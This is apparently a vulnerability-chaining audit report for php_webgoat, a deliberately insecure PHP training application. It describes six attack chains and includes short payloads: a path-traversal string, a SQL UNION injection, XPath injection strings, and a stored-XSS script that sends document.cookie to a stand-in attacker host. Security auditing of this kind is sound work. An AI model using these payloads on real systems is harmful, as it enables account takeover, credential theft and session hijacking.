# Chained Findings — php_webgoat

## Chain 1 — Unauthenticated Full Account Takeover via Source Disclosure → Cookie Forgery
**Impact: Unauthenticated admin/user impersonation across the app**

1. **[19] Arbitrary file read (PathBasedAccessControl)** — `$_POST['file']` path traversal is used to read the application's own source files (e.g., `challenges/single/WeakAuthenticationCookie/index.php`).
2. **[25] Hardcoded credentials + static secret salt** — the disclosed source reveals the static salt and the reversible "encoding" scheme used for the auth cookie.
3. **[24] Forgeable authentication cookie** — with the salt and algorithm known, the attacker computes a valid auth cookie for *any* user (including admin) without knowing their password.

**Mechanism:** Traversal payload like `file=../../../../challenges/single/WeakAuthenticationCookie/index.php` → extract salt/encoding logic → locally craft `auth=<encoded-admin-identity>` cookie → set it in browser → server accepts it as authenticated.

**Precondition:** Network access to the app; the traversal endpoint and the cookie-protected area share the same deployment (they do — same application tree).

---

## Chain 2 — SQL Injection → Plaintext Credential Dump → Account Takeover
**Impact: Full takeover of every account in the user database**

1. **[17] SQL Injection (NumericSQLInjection)** — unparameterized concatenation allows UNION/error-based extraction of the users table.
2. **[4] Plaintext password storage** — the dumped password column is directly usable; no cracking required.
3. **Login** with any extracted credential pair → authenticated access to that user's data and actions.

**Mechanism:** Inject `OR 1=1 UNION SELECT username,password,...--` into the numeric parameter → harvest cleartext credentials → replay at login.

**Precondition:** None beyond reachability of the injection point.

---

## Chain 3 — Auth Bypass → Broken Business-Layer Authorization → PII Exfiltration & Destructive Actions
**Impact: Cross-user data exposure and unauthorized deletion, from an unauthenticated starting point**

1. **[6] Fail-open authentication bypass** (or **[24]** cookie forgery from Chain 1) — attacker obtains *any* low-privilege authenticated session.
2. **[3] Missing authorization on "View"** — with the low-priv session, enumerate/view other users' records → PII exfiltration.
3. **[2] Missing authorization on "Delete"** — same session deletes other users' records.

**Mechanism:** Bypass login via malformed input that triggers the fail-open exception path → call the business-layer View/Delete endpoints directly with other users' IDs — the server never re-checks ownership.

**Precondition:** Chain 1 or 6 must succeed first to establish a session; the business layer performs no per-object authz (confirmed by findings 2 and 3).

---

## Chain 4 — Stored/Reflected XSS → Cookie Theft (No HttpOnly) → Session Hijack
**Impact: Account takeover of arbitrary victims**

1. **[21/30/32] Stored XSS** (SessionFixation email content, XSS2, XSS3) — attacker plants a payload that executes for every user viewing the page. Reflected variants ([1], [10], [16], [18], [20], [22], [29]) work as phishing links.
2. **[13/26] Session/auth cookies without HttpOnly** — payload runs `document.cookie` and exfiltrates the live session identifier.
3. **[27] No server-side invalidation on logout** — a hijacked session remains valid even after the victim logs out, extending the attacker's window.

**Mechanism:** Stored payload `<script>fetch('//attacker/?c='+document.cookie)</script>` → victim views page → cookie sent to attacker → attacker replays session cookie.

**Precondition:** Victim must view the attacker-controlled content while authenticated; cookie must be the session/auth token (it is — findings 13/26 confirm these are the auth cookies).

---

## Chain 5 — Path Traversal → Hardcoded Credentials → Authenticated Access
**Impact: Authenticated access without knowing any password**

1. **[19] Arbitrary file read** — read source of `FailOpenAuthentication`, `ForgotPassword`, `SessionFixation` lessons.
2. **[8]/[11]/[23] Hardcoded plaintext credentials** — extract valid username/password pairs from the disclosed source.
3. Log in with the extracted credentials.

**Mechanism:** Same traversal technique as Chain 1, targeting different source files.

**Precondition:** Same as Chain 1. (Subsumed by Chain 1 in practice — Chain 1 is strictly higher impact since it also yields the cookie salt.)

---

## Chain 6 — XPath Injection → Credential Extraction → Login
**Impact: Authentication bypass / user data extraction**

1. **[28] XPath injection in login query** — inject boolean/predicate logic to authenticate as an arbitrary user without a password, or use blind XPath extraction to pull credentials stored in the XML user store.
2. Log in / impersonate extracted users.

**Mechanism:** Payload like `' or '1'='1` in both fields, or incremental blind extraction (`//users/user[name='admin']/password/text()='a` substring probing) via the login response differential.

**Precondition:** None.

---

## Standalone (no meaningful chain with the above)

- **[15] Client-side price tampering (HiddenFields)** — direct financial impact (purchase at attacker-set price); server trusts the submitted price, no other vuln needed.
- **[9] Forced browsing to admin config page** — direct unauthenticated admin access by URL guessing; complete on its own.
- **[14] Hardcoded static session token (HTTPOnly lesson)** — if the token is globally static, setting the known cookie value authenticates the attacker immediately; self-sufficient.
- **[12] No rate limiting on auth check (ForgotPassword)** — enables online brute force; only chains trivially with itself.
- **[31]/[33] Client-controlled lesson-completion flags** — training-state manipulation only; no security impact beyond the lesson scope.
- **[5] Missing CSRF protection** — listed as a chain ingredient in principle, but since findings 2/3 show the server doesn't authorize actions anyway, CSRF adds nothing the attacker can't do directly; not a distinct chain.
- **[7] XSS in welcome message (FailOpenAuthentication)** — post-auth reflected XSS in a username field is effectively self-XSS; no realistic delivery to a second victim.

**Note:** Findings 13/26/27 and the XSS family are consumed by Chain 4; 19/25/24 by Chain 1; 17/4 by Chain 2; 6/2/3 by Chain 3. The remaining standalone items do not combine with anything else in a way that raises impact beyond what's already listed.